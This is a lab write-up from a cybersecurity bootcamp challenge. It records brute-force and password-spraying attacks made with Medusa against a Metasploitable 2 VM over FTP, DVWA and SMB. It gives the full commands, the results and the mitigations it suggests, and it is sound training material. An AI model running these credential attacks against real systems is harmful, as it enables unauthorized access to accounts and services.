# desafio-ciberseguranca-dio
Brute force simulation with Medusa and Kali Linux — Santander Cybersecurity Bootcamp challenge.

---
## Test Environment

- **Attacker Machine**: Kali Linux
- **Target Machine**: Metasploitable 2
- **Network**: Host-only (VirtualBox)
- **Tested Services**: FTP, HTTP (DVWA), SMB

---

## Attacks Performed

### 1. FTP - Brute Force
```bash
sudo medusa -h 192.168.56.102 -U users.txt -P senhas.txt -M ftp -t 6
````
### 2. HTTP -DVWA
```basg
medusa -h 192.168.56.102 -U users.txt -P senhas.txt -M http \
-m PAGE: '/dvwa/login.php' \
-m FORM: 'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6

```
* Simulates automated login in a web form.
* DVWA must be set to Low security.
### 3. SMB - Password Spraying
```bash
medusa -h 192.168.56.102 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```
* Try common passwords across multiple users.
* Avoid lockouts due to repeated passwords.
---
## Results Obtained
* Access obtained via FTP with the msfadmin user
* Successful login to DVWA with weak credentials
* Successful SMB user enumeration
* Inplant flag **90e5aeb30de6aa3699f150f7430b185c7bd48abde0fb539b8fb1a72c6634ed7e**
  ---
## Suggested Mitigations
1. Implement blocking for failed attempts
2. Use multi-factor authentication
3. Monitor access logs
4. Strengthen password policies

---
## Author
Renan, Offensive Security Student | Ethical Vulnerability Explorer | Dev
